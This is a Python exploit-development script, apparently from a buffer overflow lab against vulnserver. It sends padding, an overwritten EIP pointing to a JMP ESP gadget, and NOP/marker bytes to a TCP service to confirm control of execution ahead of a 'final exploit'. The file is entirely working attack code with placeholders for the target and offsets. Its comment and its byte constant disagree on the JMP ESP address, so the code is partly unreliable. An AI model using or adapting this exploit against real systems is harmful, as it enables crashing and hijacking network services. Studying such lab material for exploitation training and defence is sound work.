#!/usr/bin/env python3
import socket

TARGET_IP   = "10.10.4.64"  # CHANGE
TARGET_PORT = 9999

OFFSET_EIP  = 152           # CHANGE
# Example from your lab; MUST be updated using vulnserver / mona output on each machine
#  0x745C14A7 = \xA7\x14\x5C\x74
JMP_ESP     = b"\xA7\x14\x37\x74"  # CHANGE: little‑endian address of JMP ESP in myvuln.dll

def main():
    padding = b"A" * OFFSET_EIP
    eip     = JMP_ESP
    # Simple marker so we can see ESP is pointing into this region
    marker  = b"\x90" * 16 + b"BBBBCCCCDDDD"

    payload = padding + eip + marker

    print(f"[*] Sending {len(payload)} bytes to test JMP ESP...")
    s = socket.socket()
    s.connect((TARGET_IP, TARGET_PORT))
    s.sendall(payload)
    s.close()

    print("[*] In the crash:")
    print("  - EIP should equal your JMP ESP address.")
    print("  - ESP should point into the NOP/marker region.")
    print("If that looks correct, JMP_ESP is ready for the final exploit.")

if __name__ == "__main__":
    main()
